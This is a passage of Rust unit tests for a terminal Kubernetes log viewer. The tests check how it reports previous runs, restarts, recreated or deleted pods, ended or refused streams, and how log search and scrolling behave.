        assert!(!text.contains("p shows the run before it."), "{text}");
        let text = empty("web 3");
        let wanted = "web has printed nothing in its last run (exit code 3).";
        assert!(text.contains(wanted), "ended: {text}");
        assert!(text.contains("p shows the run before it."), "{text}");
        let text = empty("web run");
        let wanted = "web has not printed anything yet.";
        assert!(text.contains(wanted), "running: {text}");
        assert!(!text.contains("exit code"), "{text}");
    }

    fn back_off(app: &mut App) {
        set_pod(app, &["web wait"]);
        container_restarted(app);
        last_run_exited(app, 255);
    }

    // In back-off the API server gives the last run both with and without `--previous`.
    #[test]
    fn in_back_off_the_previous_run_is_not_offered() {
        for opened in ["web wait", "web 3", "web run"] {
            let mut app = on_logs(&[], 24);
            set_pod(&mut app, &[opened]);
            container_restarted(&mut app);
            last_run_exited(&mut app, 255);
            press(&mut app, 'l');
            app.log_request = None;
            answer(&mut app, &[]);
            back_off(&mut app);
            let text = all_text(&app);
            assert!(!text.contains("p previous run"), "{opened}: {text}");
            assert!(!text.contains("p shows the run"), "{opened}: {text}");
            press(&mut app, 'p');
            assert!(app.log_request.is_none(), "{opened}: p read again");
            press(&mut app, '?');
            let help = all_text(&app);
            assert!(!help.contains("previous run on / off"), "{opened}: {help}");
        }
    }

    #[test]
    fn the_previous_run_is_left_in_back_off_and_offered_again_after_it() {
        let mut app = on_logs(&[], 24);
        set_pod(&mut app, &["web run"]);
        container_restarted(&mut app);
        keys(&mut app, "lp");
        answer(&mut app, &["old"]);
        back_off(&mut app);
        assert!(all_text(&app).contains("p current run"));
        press(&mut app, 'p');
        assert!(!app.log_request.take().unwrap().spec.previous);
        answer(&mut app, &["last"]);
        press(&mut app, 'p');
        assert!(app.log_request.is_none());
        set_pod(&mut app, &["web 3"]);
        container_restarted(&mut app);
        press(&mut app, 'S');
        assert!(!app.log_request.take().unwrap().spec.previous);
        answer(&mut app, &["new"]);
        assert!(all_text(&app).contains("p previous run"));
        press(&mut app, 'p');
        assert!(app.log_request.take().unwrap().spec.previous);
    }

    fn set_run(app: &mut App, container: &str, run: &str, restarts: i32) {
        set_pod(app, &[container]);
        let status = app.pod_objs[0].status.as_mut().unwrap();
        let web = &mut status.container_statuses.as_mut().unwrap()[0];
        (web.container_id, web.restart_count) = (Some(run.into()), restarts);
    }

    // The previous run of the API server is then the one on screen, or, in a pod made again, none.
    #[test]
    fn once_another_run_began_the_previous_one_is_not_offered_until_the_next_read() {
        for (opened, restarts) in [("web 3", 2), ("web run", 2), ("web 3", 0)] {
            let case = format!("{opened}, then {restarts} restarts");
            let mut app = on_logs(&[], 24);
            set_run(&mut app, opened, "a", 1);
            press(&mut app, 'l');
            app.log_request = None;
            answer(&mut app, &[]);
            assert!(all_text(&app).contains("p previous run"), "{case}");
            set_run(&mut app, "web run", "b", restarts);
            let text = all_text(&app);
            assert!(!text.contains("p previous run"), "{case}: {text}");
            assert!(!text.contains("p shows the run"), "{case}: {text}");
            press(&mut app, 'p');
            assert!(app.log_request.is_none(), "{case}: p read again");
            press(&mut app, '?');
            let help = all_text(&app);
            assert!(!help.contains("previous run on / off"), "{case}: {help}");
            press(&mut app, '?');
            press(&mut app, 'S');
            assert!(!app.log_request.take().unwrap().spec.previous, "{case}");
            answer(&mut app, &["new"]);
            let offered = all_text(&app).contains("p previous run");
            assert_eq!(offered, restarts > 0, "{case}");
        }
    }

    #[test]
    fn the_previous_run_of_a_deleted_pod_is_not_offered_but_the_way_back_is() {
        let open = |typed: &str| {
            let mut app = on_logs(&[], 24);
            set_run(&mut app, "web 3", "a", 1);
            keys(&mut app, typed);
            app.log_request = None;
            answer(&mut app, &[]);
            app
        };
        let mut app = open("l");
        assert!(all_text(&app).contains("p previous run"));
        app.pod_objs.clear();
        let text = all_text(&app);
        assert!(!text.contains("p previous run"), "{text}");
        assert!(!text.contains("p shows the run"), "{text}");
        press(&mut app, 'p');
        assert!(app.log_request.is_none(), "p read again");
        press(&mut app, '?');
        let help = all_text(&app);
        assert!(!help.contains("previous run on / off"), "{help}");

        let mut app = open("lp");
        app.pod_objs.clear();
        assert!(all_text(&app).contains("p current run"));
        press(&mut app, 'p');
        assert!(!app.log_request.take().unwrap().spec.previous);
    }

    #[test]
    fn a_log_that_is_not_followed_is_read_again_once_the_container_has_another_run() {
        // In back-off, ended, and a pod made again.
        for (opened, restarts) in [("web wait", 2), ("web 3", 2), ("web 3", 0)] {
            let case = format!("{opened}, then {restarts} restarts");
            let mut app = on_logs(&[], 24);
            set_run(&mut app, opened, "a", 1);
            press(&mut app, 'l');
            app.log_request = None;
            answer(&mut app, &["old"]);
            assert!(!all_text(&app).contains("r resume"), "{case}: same run");
            press(&mut app, 'r');
            assert!(app.log_request.is_none(), "{case}: same run read again");
            set_run(&mut app, "web run", "b", restarts);
            let text = all_text(&app);
            assert!(text.contains("r resume"), "{case}: {text}");
            press(&mut app, '?');
            let help = all_text(&app);
            assert!(help.contains("resume the log"), "{case}: {help}");
            press(&mut app, '?');
            press(&mut app, 'r');
            let spec = app.log_request.take().unwrap().spec;
            assert_eq!((spec.run.as_deref(), spec.follow), (Some("b"), true));
            feed(&mut app, crate::app::LogEvent::Open);
            assert!(!all_text(&app).contains("r resume"), "{case}: read");
        }
    }

    #[test]
    fn another_run_is_not_offered_where_it_cannot_be_read_or_p_leads_to_it() {
        let open = |typed: &str| {
            let mut app = on_logs(&[], 24);
            set_run(&mut app, "web 3", "a", 1);
            keys(&mut app, typed);
            app.log_request = None;
            app
        };
        let mut app = open("lp");
        answer(&mut app, &["old"]);
        set_run(&mut app, "web run", "b", 2);
        assert!(!all_text(&app).contains("r resume"), "previous run");

        let mut app = open("l");
        let (kind, text) = (ApiFailure::Denied, "no".into());
        feed(
            &mut app,
            crate::app::LogEvent::Refused(Failure { kind, text }),
        );
        set_run(&mut app, "web run", "b", 2);
        assert!(!all_text(&app).contains("r resume"), "denied");

        let mut app = open("l");
        answer(&mut app, &["old"]);
        set_run(&mut app, "web wait", "b", 0);
        let status = app.pod_objs[0].status.as_mut().unwrap();
        status.container_statuses.as_mut().unwrap()[0].container_id = None;
        assert!(!all_text(&app).contains("r resume"), "not started yet");
    }

    #[test]
    fn a_container_that_has_started_meanwhile_is_not_said_to_wait_and_r_reads_it() {
        let mut app = on_logs(&[], 24);
        set_pod(&mut app, &["web wait"]);
        press(&mut app, 'l');
        assert!(!all_text(&app).contains("r resume"));
        set_run(&mut app, "web run", "a", 0);
        let text = all_text(&app);
        assert!(text.contains("  web has started.  "), "{text}");
        assert!(text.contains("  r reads the log.  "), "{text}");
        assert!(!text.contains("has not started"), "{text}");
        press(&mut app, 'r');
        assert!(app.log_request.take().unwrap().spec.follow);

        let mut app = on_pod(&["web wait", "sidecar wait"], 24);
        pick_all(&mut app);
        set_pod(&mut app, &["web run", "sidecar wait"]);
        let text = all_text(&app);
        assert!(
            text.contains("  A container of two has started.  "),
            "{text}"
        );
        assert!(!text.contains("has started yet"), "{text}");
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app), [("web".to_owned(), true, 1000)]);
    }

    #[test]
    fn a_read_of_one_container_takes_its_run_also_from_a_pod_made_again_with_more_of_them() {
        let mut app = on_logs(&[], 24);
        set_run(&mut app, "web run", "a", 1);
        press(&mut app, 'l');
        answer(&mut app, &["old"]);
        set_pod(&mut app, &["log run", "web run"]);
        let status = app.pod_objs[0].status.as_mut().unwrap();
        let web = &mut status.container_statuses.as_mut().unwrap()[1];
        (web.container_id, web.restart_count) = (Some("b".into()), 1);
        assert!(!all_text(&app).contains("p previous run"));
        press(&mut app, 'S');
        let request = app.log_request.take().unwrap();
        assert_eq!(request.spec.container, "web");
        answer(&mut app, &["new"]);
        let text = all_text(&app);
        assert!(text.contains("p previous run"), "{text}");
    }

    #[test]
    fn the_previous_run_on_screen_is_left_after_the_container_started_again() {
        let mut app = on_logs(&[], 24);
        set_run(&mut app, "web run", "a", 1);
        keys(&mut app, "lp");
        answer(&mut app, &["old"]);
        set_run(&mut app, "web run", "b", 2);
        assert!(all_text(&app).contains("p current run"));
        press(&mut app, 'p');
        assert!(!app.log_request.take().unwrap().spec.previous);
        answer(&mut app, &["new"]);
        assert!(all_text(&app).contains("p previous run"));
    }

    #[test]
    fn the_end_of_the_previous_run_names_the_code_of_that_run() {
        let previous = |container: &str, last: Option<i32>| {
            let mut app = on_logs(&[], 24);
            let backs_off = container == "web wait";
            // In back-off `p` is not offered: the run before was opened while it still ran.
            set_pod(&mut app, &[if backs_off { "web run" } else { container }]);
            container_restarted(&mut app);
            if let Some(code) = last {
                last_run_exited(&mut app, code);
            }
            press(&mut app, 'l');
            press(&mut app, 'p');
            assert!(app.log_request.as_ref().unwrap().spec.previous);
            if backs_off {
                back_off(&mut app);
            }
            answer(&mut app, &["bye"]);
            all_text(&app)
        };
        let with_255 = "── end of the previous run: the container exited with code 255 ──";
        for container in ["web 3", "web wait", "web run"] {
            let text = previous(container, Some(255));
            assert!(text.contains(with_255), "{container}: {text}");
        }
        let without = "── end of the previous run: the container exited ──";
        for container in ["web 3", "web wait", "web run"] {
            let text = previous(container, None);
            assert!(text.contains(without), "{container}: {text}");
        }
    }

    #[test]
    fn an_ended_stream_says_why_and_resume_reads_again() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 3)));
        feed(&mut app, crate::app::LogEvent::End(Ok(())));
        let rows = screen(120, 36, &app);
        assert!(rows[3].contains("○ ended"));
        let note = "── stream ended: the connection to the API server dropped · r resume ──";
        assert!(rows.join("\n").contains(note));
        assert!(!rows[35].contains("f pause") && rows[35].contains("r resume"));
        container_restarted(&mut app);
        let text = screen(120, 36, &app).join("\n");
        assert!(text.contains("stream ended: the container restarted · r resume"));
        press(&mut app, 'r');
        let request = app.log_request.take().unwrap();
        assert!(request.spec.follow && request.id == app.log.as_ref().unwrap().id);
        let text = screen(120, 36, &app).join("\n");
        assert!(
            !text.contains("stream ended"),
            "a resume starts reading again"
        );
    }

    #[test]
    fn a_followed_container_in_back_off_exited_and_its_connection_did_not_drop() {
        let mut app = on_pod(&["web run"], 24);
        answer(&mut app, &["tick"]);
        set_pod(&mut app, &["web wait"]);
        let dropped = "── stream ended: the connection to the API server dropped · r resume ──";
        let text = all_text(&app);
        assert!(text.contains(dropped), "without a last run: {text}");
        last_run_exited(&mut app, 42);
        let text = all_text(&app);
        let exited = "── stream ended: the container exited with code 42 · r resume ──";
        assert!(text.contains(exited), "{text}");
        container_restarted(&mut app);
        let text = all_text(&app);
        assert!(
            text.contains("the container restarted · r resume"),
            "{text}"
        );
    }

    // The container, its run, restarts and last exit code, and the pod's uid.
    type Status = (&'static str, &'static str, i32, i32, &'static str);

    fn set_status(app: &mut App, (container, run, restarts, last, uid): Status) {
        set_run(app, container, run, restarts);
        last_run_exited(app, last);
        app.pod_objs[0].metadata.uid = Some(uid.into());
    }

    // Whether `p` is offered, the closing line of a log with a line, the text of one without.
    fn run_on_screen(first: Status, now: Status, typed: &str) -> (bool, String, String) {
        let read = |lines: &[&str]| {
            let mut app = on_logs(&[], 24);
            set_status(&mut app, first);
            keys(&mut app, typed);
            let spec = app.log_request.take().unwrap().spec;
            assert_eq!(spec.previous, typed == "lp");
            if spec.follow && first == now {
                feed(&mut app, crate::app::LogEvent::Open);
            } else {
                answer(&mut app, lines);
            }
            set_status(&mut app, now);
            app
        };
        let (full, empty) = (read(&["x"]), read(&[]));
        let offers = |app: &App| {
            let text = all_text(app);
            text.contains("p previous run") || text.contains("p current run")
        };
        assert_eq!(offers(&full), offers(&empty));
        let rows = screen(80, 24, &empty);
        let texts = rows[4..20].iter().map(|r| r.trim_matches(['│', ' ']));
        let texts = texts.filter(|r| !r.is_empty() && !r.starts_with("── "));
        (
            offers(&full),
            closing(&full).0,
            Vec::from_iter(texts).join(" "),
        )
    }

    #[test]
    fn the_run_on_screen_and_its_end_are_told_the_same_everywhere() {
        let running = ("web run", "a", 1, 255, "u");
        let exited = ("web 3", "a", 1, 255, "u");
        let back_off = ("web wait", "a", 1, 3, "u");
        let restarted = ("web run", "b", 2, 3, "u");
        let restarted_and_exited = ("web 7", "b", 2, 3, "u");
        let restarted_in_back_off = ("web wait", "b", 2, 7, "u");
        let made_again = ("web run", "c", 0, 0, "v");
        let made_again_and_exited = ("web 7", "c", 0, 0, "v");
        let ended = |why: &str| format!("── stream ended: {why} · r resume ──");
        let code_3 = ended("the container exited with code 3");
        let another = ended("the container restarted");
        let new_pod = ended("the pod was deleted and made again");
        let nothing_yet = "web has not printed anything yet.";
        let nothing = "web has printed nothing in its last run (exit code 3).";
        let nothing_and_p = format!("{nothing} p shows the run before it.");
        let table = [
            // A followed one that has ended shows its closing line also without a line.
            (running, running, true, "", nothing_yet),
            (running, exited, true, &*code_3, ""),
            (running, back_off, false, &code_3, ""),
            (running, restarted, false, &another, ""),
            (running, restarted_and_exited, false, &another, ""),
            (running, restarted_in_back_off, false, &another, ""),
            (running, made_again, false, &new_pod, ""),
            (running, made_again_and_exited, false, &new_pod, ""),
            (exited, exited, true, "", &nothing_and_p),
            (exited, back_off, false, "", nothing),
            (exited, restarted, false, "", nothing),
            (exited, restarted_and_exited, false, "", nothing),
            (exited, made_again, false, "", nothing),
            (exited, made_again_and_exited, false, "", nothing),
            (back_off, back_off, false, "", nothing),
            (back_off, restarted, false, "", nothing),
            (back_off, restarted_and_exited, false, "", nothing),
            (back_off, restarted_in_back_off, false, "", nothing),
            (back_off, made_again, false, "", nothing),
        ];
        let before = "── end of the previous run: the container exited with code 255 ──";
        let nothing_before = "web printed nothing in its previous run.";
        for (first, now, offered, line, text) in table {
            let told = run_on_screen(first, now, "l");
            let wanted = (offered, line.to_owned(), text.to_owned());
            assert_eq!(told, wanted, "{first:?}, then {now:?}");
            // In back-off `p` does not open the run before it.
            if first != back_off {
                let told = run_on_screen(first, now, "lp");
                let wanted = (true, before.to_owned(), nothing_before.to_owned());
                assert_eq!(told, wanted, "{first:?}, then {now:?}, with p");
            }
        }
    }

    #[test]
    fn a_container_that_waits_without_the_id_of_its_run_has_not_restarted() {
        let mut app = on_logs(&[], 24);
        set_status(&mut app, ("web run", "a", 1, 255, "u"));
        press(&mut app, 'l');
        answer(&mut app, &["x"]);
        set_status(&mut app, ("web wait", "a", 1, 3, "u"));
        let status = app.pod_objs[0].status.as_mut().unwrap();
        status.container_statuses.as_mut().unwrap()[0].container_id = None;
        let exited = "── stream ended: the container exited with code 3 · r resume ──";
        assert_eq!(closing(&app).0, exited);
        assert!(!all_text(&app).contains("p previous run"));
    }

    #[test]
    fn an_empty_log_that_is_still_followed_is_not_said_to_be_over_before_its_stream_ends() {
        let mut app = on_logs(&[], 24);
        set_status(&mut app, ("web run", "a", 1, 255, "u"));
        press(&mut app, 'l');
        feed(&mut app, crate::app::LogEvent::Open);
        set_status(&mut app, ("web 3", "a", 1, 255, "u"));
        let text = all_text(&app);
        assert!(text.contains("web has not printed anything yet."), "{text}");
        assert!(!text.contains("exit code"), "{text}");
    }

    fn made_again(app: &mut App, containers: &[&str]) {
        set_pod(app, containers);
        app.pod_objs[0].metadata.uid = Some("another".into());
    }

    #[test]
    fn a_followed_pod_that_was_made_again_is_not_said_to_have_dropped_or_exited() {
        let wanted = "── stream ended: the pod was deleted and made again · r resume ──";
        for now in ["web run", "web 7", "web wait"] {
            let mut app = on_pod(&["web run"], 24);
            answer(&mut app, &["tick"]);
            made_again(&mut app, &[now]);
            assert_eq!(closing(&app), (wanted.to_owned(), true), "{now}");
            press(&mut app, 'r');
            // One that has not started has nothing to read yet.
            let reads = app.log_request.take().is_some();
            assert_eq!(reads, now != "web wait", "{now}");
            assert_eq!(closing(&app).0, "", "{now}");
        }
        let mut app = on_pod(&["web run"], 24);
        made_again(&mut app, &["web run"]);
        press(&mut app, 'S');
        answer(&mut app, &["tick"]);
        set_pod_uid_kept(&mut app, "web 7");
        let exited = "── stream ended: the container exited with code 7 · r resume ──";
        assert_eq!(closing(&app).0, exited, "the new pod is the one read now");
    }

    fn set_pod_uid_kept(app: &mut App, container: &str) {
        let uid = app.pod_objs[0].metadata.uid.clone();
        set_pod(app, &[container]);
        app.pod_objs[0].metadata.uid = uid;
    }

    #[test]
    fn a_read_of_all_says_that_the_pod_was_made_again() {
        let wanted = "── stream ended: the pod was deleted and made again · r resume ──";
        let mut app = all_with(&THREE, vec![(2, Ok(()))]);
        made_again(&mut app, &THREE);
        assert_eq!(closing(&app), (wanted.to_owned(), true), "one has ended");
        feed(&mut app, crate::app::LogEvent::Over(1, Ok(())));
        feed(&mut app, crate::app::LogEvent::End(Ok(())));
        assert_eq!(closing(&app), (wanted.to_owned(), true), "all have ended");
    }

    #[test]
    fn a_stream_that_broke_says_so_also_when_the_pod_was_made_again() {
        let mut app = on_pod(&["web run"], 24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 3)));
        feed(&mut app, reset());
        made_again(&mut app, &["web run"]);
        let dropped = "── stream ended: the connection to the API server dropped · r resume ──";
        assert_eq!(closing(&app).0, dropped);
    }

    #[test]
    fn g_on_an_ended_log_never_shows_following_or_offers_to_pause() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("line", 100)));
        press(&mut app, 'k');
        feed(&mut app, crate::app::LogEvent::End(Ok(())));
        press(&mut app, 'G');
        let rows = screen(120, 24, &app);
        let text = rows.join("\n");
        assert!(text.contains("○ ended"), "{text}");
        assert!(!text.contains("following") && !text.contains("f pause"));
    }

    #[test]
    fn a_broken_stream_is_a_dropped_connection_and_a_deleted_pod_cannot_resume() {
        let mut app = following(24);
        let failure = Failure {
            kind: ApiFailure::Other("reset".into()),
            text: "reset".into(),
        };
        feed(&mut app, crate::app::LogEvent::End(Err(failure)));
        container_restarted(&mut app);
        let text = screen(120, 36, &app).join("\n");
        assert!(text.contains("the connection to the API server dropped"));
        app.pod_objs.clear();
        let rows = screen(120, 36, &app);
        assert!(
            rows.join("\n")
                .contains("── stream ended: the pod was deleted ──")
        );
        assert!(!rows[35].contains("r resume"));
        press(&mut app, 'r');
        assert!(app.log_request.is_none());
    }

    #[test]
    fn a_read_that_breaks_part_way_never_looks_complete() {
        for previous in [false, true] {
            let mut app = on_logs(&["crash"], 24);
            press(&mut app, 'l');
            if previous {
                press(&mut app, 'p');
            }
            feed(&mut app, crate::app::LogEvent::Lines(lines_of("old", 3)));
            let failure = Failure {
                kind: ApiFailure::Other("reset".into()),
                text: "reset".into(),
            };
            feed(&mut app, crate::app::LogEvent::End(Err(failure)));
            let text = screen(120, 36, &app).join("\n");
            assert!(text.contains("stream ended: the connection"), "{text}");
            assert!(text.contains("r resume"));
        }
    }

    #[test]
    fn a_log_that_is_refused_later_keeps_its_lines_and_names_the_reason_until_it_is_read_again() {
        let refused = |kind: ApiFailure| {
            let mut app = on_logs(&["crash"], 24);
            press(&mut app, 'l');
            feed(&mut app, crate::app::LogEvent::Lines(lines_of("old", 3)));
            let text = "too many requests".into();
            feed(
                &mut app,
                crate::app::LogEvent::Refused(Failure { kind, text }),
            );
            app.log_request = None;
            app
        };
        let mut app = refused(ApiFailure::Denied);
        let text = screen(80, 24, &app).join("\n");
        let line = "── stream ended: you may not read this log any more (get pods/log) ──";
        assert!(text.contains(line) && text.contains("old"), "{text}");
        assert!(!text.contains("r resume"), "{text}");
        press(&mut app, 'r');
        assert!(app.log_request.is_none());

        let mut app = refused(ApiFailure::Other("too many requests".into()));
        let text = screen(80, 24, &app).join("\n");
        let line = "── stream ended: too many requests · r resume ──";
        assert!(text.contains(line), "{text}");
        press(&mut app, 'r');
        assert!(app.log_request.is_some());
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 1)));
        feed(&mut app, reset());
        let text = screen(80, 24, &app).join("\n");
        assert!(text.contains("stream ended: the connection"), "{text}");
    }

    #[test]
    fn a_long_refusal_shows_its_cause_and_the_key_and_not_the_address_it_asked() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("old", 3)));
        let url = format!("https://10.0.0.5:10250/containerLogs/{}", "x".repeat(90));
        let cause = "dial tcp 10.0.0.5:10250: connect: connection refused";
        let text = format!("Get \"{url}\": {cause}");
        let kind = ApiFailure::Other(text.clone());
        feed(
            &mut app,
            crate::app::LogEvent::Refused(Failure { kind, text }),
        );
        let wide = screen(120, 36, &app).join("\n");
        let line = format!("── stream ended: {cause} · r resume ──");
        assert!(wide.contains(&line), "{wide}");
        let narrow = screen(80, 24, &app).join("\n");
        assert!(
            narrow.contains("── stream ended: dial tcp 10.0.0.5:10250"),
            "{narrow}"
        );
        assert!(narrow.contains("… · r resume ──"), "{narrow}");
    }

    #[test]
    fn a_container_that_never_ran_says_so_and_asks_for_nothing() {
        let mut app = on_logs(&["bad-image"], 24);
        press(&mut app, 'l');
        assert!(app.log_request.is_none());
        let text = screen(80, 24, &app).join("\n");
        assert!(
            text.contains("has not started: ImagePullBackOff."),
            "{text}"
        );
        assert!(text.contains("There is no log until a container runs."));
        assert!(text.contains("○ not started ─╮"), "{text}");
        assert!(!text.contains("○ ended"));
    }

    #[test]
    fn the_picker_lists_the_init_container_first_and_picking_reads_it() {
        let mut app = on_logs(&["init-crash"], 24);
        press(&mut app, 'l');
        let view = app.log.as_ref().unwrap();
        assert!(view.targets[0].init && view.current == 0);
        app.log_request = None;
        answer(&mut app, &[]);
        press(&mut app, 'c');
        let text = screen(80, 24, &app).join("\n");
        assert!(
            text.contains("init container") && text.contains("current"),
            "{text}"
        );
        press(&mut app, 'j');
        crate::app::handle_key(
            &mut app,
            ratatui::crossterm::event::KeyEvent::from(ratatui::crossterm::event::KeyCode::Enter),
        );
        let view = app.log.as_ref().unwrap();
        assert!(view.picker.is_none() && view.current == 1);
        // The regular container waits for the failing init one: nothing to read yet.
        assert!(app.log_request.is_none());
        assert!(screen(80, 24, &app).join("\n").contains("has not started"));
    }

    #[test]
    fn a_denied_log_names_the_missing_permission_and_offers_no_retry() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        let id = app.log.as_ref().unwrap().id;
        let failure = Failure {
            kind: ApiFailure::Denied,
            text: "forbidden".into(),
        };
        crate::app::apply_log(&mut app, id, crate::app::LogEvent::End(Err(failure)));
        let rows = screen(80, 24, &app);
        let text = rows.join("\n");
        assert!(text.contains("Missing permission: get on pods/log in namespace lab."));
        assert!(rows[3].contains("× denied"));
        assert!(!rows[23].contains("try again"));
    }

    #[test]
    fn the_window_follows_the_newest_line_and_scrolls_back() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        let lines: Vec<String> = (0..100).map(|i| format!("line {i}")).collect();
        answer(
            &mut app,
            &lines.iter().map(String::as_str).collect::<Vec<_>>(),
        );
        assert!(screen(80, 24, &app)[19].contains("line 99"));
        press(&mut app, 'g');
        assert!(screen(80, 24, &app)[4].contains("line 0"));
        press(&mut app, 'G');
        assert!(screen(80, 24, &app)[19].contains("line 99"));
    }

    fn keys(app: &mut App, text: &str) {
        text.chars().for_each(|c| press(app, c));
    }

    fn push(app: &mut App, code: ratatui::crossterm::event::KeyCode) {
        crate::app::handle_key(app, ratatui::crossterm::event::KeyEvent::from(code));
    }

    // Rows 4-19 of an 80x24 screen: the body of a view.
    fn body_of(app: &App) -> Vec<String> {
        screen(80, 24, app)[4..20].to_vec()
    }

    fn current_row(app: &App) -> Option<String> {
        let mut marked = body_of(app).into_iter().filter(|r| r.starts_with("│▶"));
        let row = marked.next().map(|r| {
            r[6..]
                .trim_end_matches(['║', '█', '▲', '▼', '│'])
                .trim()
                .to_owned()
        });
        assert!(marked.next().is_none(), "one current line");
        row
    }

    fn prompt_row(app: &App) -> String {
        let row = body_of(app).pop().unwrap();
        row.trim_matches(['│', '║', '█', '▼']).trim_end().to_owned()
    }

    #[test]
    fn a_log_search_goes_through_its_matches_and_each_esc_undoes_one_step() {
        use ratatui::crossterm::event::KeyCode::{Down, Enter, Esc, Up};
        let mut app = following(24);
        app.selected = 0;
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 100)));
        assert!(screen(120, 24, &app)[23].contains("f pause   / search   j/k scroll"));
        keys(&mut app, "/TICK 2");
        // The window shows 85-99, so the search starts again at the top: 2, 20-29.
        assert_eq!(current_row(&app).as_deref(), Some("tick 2"));
        assert_eq!(prompt_row(&app), " / TICK 2█   1 of 11 lines");
        let rows = screen(80, 24, &app);
        assert!(
            rows[3].contains("○ paused") && rows[20].contains(" esc clear ─╯"),
            "{rows:?}"
        );
        assert_eq!(
            rows[23].trim_end(),
            "  type to search  ⏎ keep  esc clear  ↑↓ previous / next"
        );
        push(&mut app, Down);
        assert_eq!(current_row(&app).as_deref(), Some("tick 20"));
        push(&mut app, Up);
        push(&mut app, Up);
        assert_eq!(current_row(&app).as_deref(), Some("tick 29"));
        assert_eq!(prompt_row(&app), " / TICK 2█   11 of 11 lines");
        push(&mut app, Enter);
        let rows = screen(120, 24, &app);
        assert!(rows[20].contains(" esc clear search ─╯"), "{}", rows[20]);
        assert!(rows[23].starts_with("  n/N next / previous   f follow   / search   j/k scroll"));
        assert!(rows[23].contains("esc clear search") && !rows[23].contains("esc close"));
        assert!(rows[22].contains("--tail=1000 -f") && !rows[22].contains("grep"));
        press(&mut app, 'n');
        assert_eq!(current_row(&app).as_deref(), Some("tick 2"));
        press(&mut app, 'N');
        press(&mut app, 'N');
        assert_eq!(current_row(&app).as_deref(), Some("tick 28"));
        assert_eq!(prompt_row(&app), " / TICK 2   10 of 11 lines");
        push(&mut app, Esc);
        assert!(app.log.is_some() && !app.typing);
        assert_eq!(current_row(&app), None);
        assert!(!body_of(&app).join("").contains(" / "));
        assert!(
            screen(80, 24, &app)[3].contains("○ paused"),
            "clearing does not follow again"
        );
        press(&mut app, 'f');
        assert!(screen(80, 24, &app)[3].contains("● following"));
        push(&mut app, Esc);
        assert!(app.log.is_none());
    }

    #[test]
    fn esc_in_the_search_prompt_clears_it_and_a_new_view_starts_without_a_search() {
        use ratatui::crossterm::event::KeyCode::{Backspace, Enter, Esc};
        let mut app = on_logs(&["bad-image", "crash", "web"], 24);
        app.selected = 2;
        press(&mut app, 'l');
        feed(&mut app, crate::app::LogEvent::Open);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 100)));
        keys(&mut app, "/q?");
        crate::app::handle_paste(&mut app, "x\ny");
        assert_eq!(app.log.as_ref().unwrap().search.text, "q?xy");
        assert_eq!(prompt_row(&app), " / q?xy█   no match");
        assert!(!app.quit && !app.help && app.filter.is_empty());
        assert!(
            screen(80, 24, &app)[3].contains("● following"),
            "nothing to go to"
        );
        push(&mut app, Esc);
        assert!(!app.typing && app.log.as_ref().unwrap().search.text.is_empty());
        keys(&mut app, "/99");
        push(&mut app, Backspace);
        push(&mut app, Backspace);
        assert_eq!(current_row(&app), None);
        assert_eq!(prompt_row(&app), " / █");
        push(&mut app, Enter);
        assert!(!body_of(&app).join("").contains(" / "));
        keys(&mut app, "/99");
        push(&mut app, Enter);
        press(&mut app, '/');
        press(&mut app, 'x');
        assert_eq!(prompt_row(&app), " / 99x█   no match");
        push(&mut app, Esc);
        push(&mut app, Esc);
        assert!(app.log.is_none() && app.selected == 2, "{}", app.selected);
        press(&mut app, 'l');
        assert!(app.log.as_ref().unwrap().search.text.is_empty() && !app.typing);
    }

    #[test]
    fn a_match_on_screen_moves_nothing_and_one_line_is_counted_in_the_singular() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 100)));
        press(&mut app, 'k');
        press(&mut app, 'k');
        let top = |app: &App| body_of(app)[0].chars().take(20).collect::<String>();
        let before = top(&app);
        keys(&mut app, "/tick 91");
        assert_eq!(top(&app), before);
        assert_eq!(current_row(&app).as_deref(), Some("tick 91"));
        assert_eq!(prompt_row(&app), " / tick 91█   1 of 1 line");
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        assert_eq!(top(&app), before);
    }

    #[test]
    fn the_current_line_stays_on_its_text_until_it_is_dropped() {
        let mut app = following(24);
        feed(
            &mut app,
            crate::app::LogEvent::Lines(lines_of("tick", 5000)),
        );
        keys(&mut app, "/tick 10");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert_eq!(current_row(&app).as_deref(), Some("tick 10"));
        press(&mut app, 'n');
        assert_eq!(current_row(&app).as_deref(), Some("tick 100"));
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 50)));
        assert_eq!(current_row(&app).as_deref(), Some("tick 100"));
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 200)));
        assert_eq!(current_row(&app), None);
        // 250 lines are gone: "tick 1000" to "tick 1099" are left, and no line is current.
        assert_eq!(prompt_row(&app), " / tick 10   100 lines");
        press(&mut app, 'n');
        assert_eq!(current_row(&app).as_deref(), Some("tick 1000"));
    }

    #[test]
    fn lines_that_arrive_during_a_search_are_searched_too() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 3)));
        keys(&mut app, "/new");
        assert_eq!(prompt_row(&app), " / new█   no match");
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 2)));
        assert_eq!(prompt_row(&app), " / new█   2 lines");
        assert_eq!(current_row(&app), None);
        push(&mut app, ratatui::crossterm::event::KeyCode::Down);
        assert_eq!(current_row(&app).as_deref(), Some("new 0"));
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 6000)));
        assert_eq!(prompt_row(&app), " / new█   5000 lines");
    }

    #[test]
    fn another_read_keeps_the_text_and_drops_the_current_line() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        answer(&mut app, &["one", "two", "one"]);
        keys(&mut app, "/one");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert!(current_row(&app).is_some());
